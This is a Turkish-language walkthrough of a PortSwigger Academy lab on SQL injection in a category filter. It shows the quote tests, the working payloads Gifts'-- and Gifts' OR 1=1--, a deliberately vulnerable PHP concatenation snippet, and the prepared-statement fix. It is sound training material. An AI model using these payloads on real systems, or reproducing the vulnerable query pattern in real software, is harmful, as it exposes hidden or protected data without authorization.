---
title: "SQL injection vulnerability in WHERE clause allowing retrieval of hidden data"
short_title: "SQLi · WHERE clause bypass"
slug: sqli-where-clause-hidden-data
order: 1
date: 2026-10-15
platform: "PortSwigger Academy"
lab_url: "https://portswigger.net/web-security/sql-injection/lab-retrieve-hidden-data"
category: "SQL Injection"
difficulty: "Apprentice"
tags: [sqli, burp-suite, owasp-a03]
description: "Kategori filtresindeki string birleştirme, WHERE koşulunu yorum satırına çevirerek yayımlanmamış ürünlerin listelenmesine izin veriyor."
tldr:
  vuln: "`category` parametresinde string bağlamında SQL injection"
  impact: "`released = 1` iş kuralı atlatılarak yayımlanmamış tüm ürünler listelenir"
  root_cause: "Kullanıcı girdisi SQL sorgusuna string birleştirme ile ekleniyor"
  fix: "Parametreli sorgular (prepared statements) ve en az ayrıcalıklı veritabanı kullanıcısı"
---

## Senaryo

Uygulama ürünleri kategoriye göre filtrelerken aşağıdakine benzer bir SQL sorgusu çalıştırıyor:

```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

`released = 1` koşulu henüz yayımlanmamış ürünleri gizliyor. Hedef, bu koşulu devre dışı bırakıp yayımlanmamış ürünleri listeletmek.

## Keşif

Bir kategori seçildiğinde değer, sorgu dizesindeki `category` parametresiyle sunucuya gidiyor:

```http
GET /filter?category=Gifts HTTP/2
Host: <lab-id>.web-security-academy.net
```

Parametre doğrudan listelenen ürünleri belirlediği için bir veritabanı sorgusuna taşındığı neredeyse kesin. Asıl soru, değerin sorguya **nasıl** eklendiği.

## Analiz

Değerin bir string literal içine birleştirilip birleştirilmediğini anlamak için tırnak testi yeterli:

| Girdi | Yanıt | Yorum |
|---|---|---|
| `Gifts` | `200 OK` | Normal davranış |
| `Gifts'` | `500 Internal Server Error` | Tırnak string'i erken kapattı, sorgu bozuldu |
| `Gifts''` | `200 OK` | Kaçışlanmış tırnak; sorgu yeniden geçerli |

Tek tırnağın sorguyu bozması, iki tırnağın ise düzeltmesi girdinin `'...'` arasına doğrudan yazıldığını gösteriyor. Hipotez doğrulandı: string bağlamında SQL injection.

## İstismar

İlk adımda sorgunun geri kalanını yorum satırına çevirmek `released = 1` koşulunu kaldırmaya yeter:

```http
GET /filter?category=Gifts'-- HTTP/2
```

Sunucuda oluşan sorgu:

```sql
SELECT * FROM products WHERE category = 'Gifts'--' AND released = 1
```

Bu, Gifts kategorisindeki yayımlanmamış ürünleri de döndürür. Tüm kategorileri kapsamak için koşulu her satırda doğru olacak şekilde genişletmek gerekiyor:

```http
GET /filter?category=Gifts'+OR+1=1-- HTTP/2
```

```sql
SELECT * FROM products WHERE category = 'Gifts' OR 1=1--' AND released = 1
```

`OR 1=1` her satır için doğru olduğundan veritabanı yayımlanmış ya da yayımlanmamış tüm ürünleri döndürür ve lab çözülür.

> **NOT** Yorum sözdizimi veritabanına göre değişir. MySQL'de `--` sonrasında bir boşluk zorunludur (`-- `, URL'de `--+`); alternatif olarak `#` (`%23`) kullanılabilir. Oracle ve PostgreSQL'de `--` tek başına yeterlidir.
{: .note }

## Kök neden

Uygulama kullanıcı girdisini sorgu metnine string birleştirme ile ekliyor. Bu durumda veritabanı verinin nerede bittiğini ve SQL'in nerede başladığını ayırt edemez; girdideki tek bir tırnak, verinin kod olarak yorumlanmasına yol açar.

```php
// Zafiyetli
$sql = "SELECT * FROM products WHERE category = '" . $_GET['category'] . "' AND released = 1";
$rows = $pdo->query($sql)->fetchAll();
```

## Düzeltme

Kalıcı çözüm parametreli sorgulardır. Sorgu yapısı ve veri veritabanına ayrı ayrı iletilir; girdi ne içerirse içersin yalnızca veri olarak ele alınır.

```php
// Güvenli
$stmt = $pdo->prepare('SELECT * FROM products WHERE category = :category AND released = 1');
$stmt->execute(['category' => $_GET['category']]);
$rows = $stmt->fetchAll();
```

Ek savunma katmanları:

- Uygulamanın veritabanı kullanıcısı yalnızca ihtiyaç duyduğu tablo ve işlemlere yetkili olmalı (en az ayrıcalık).
- Kategori gibi sınırlı değer kümeleri sunucu tarafında bir izin listesiyle (allowlist) doğrulanabilir.
- Hata sayfaları veritabanı hatalarını kullanıcıya yansıtmamalı; buradaki `500` yanıtı bile keşfi hızlandırdı.

## Çıkarımlar

- Tek tırnak / çift tırnak testi, string bağlamındaki injection'ı doğrulamanın en hızlı yolu.
- `OR 1=1` zararsız görünür ama aynı parametre bir `UPDATE` ya da `DELETE` sorgusuna da gidiyorsa tüm tabloyu etkileyebilir; gerçek hedeflerde dikkatli kullanılmalı.
- Girdi filtreleme ya da tırnak kaçışlama bir çözüm değil, bir yamadır. Doğru düzeltme sorgu ile veriyi yapısal olarak ayırmaktır.
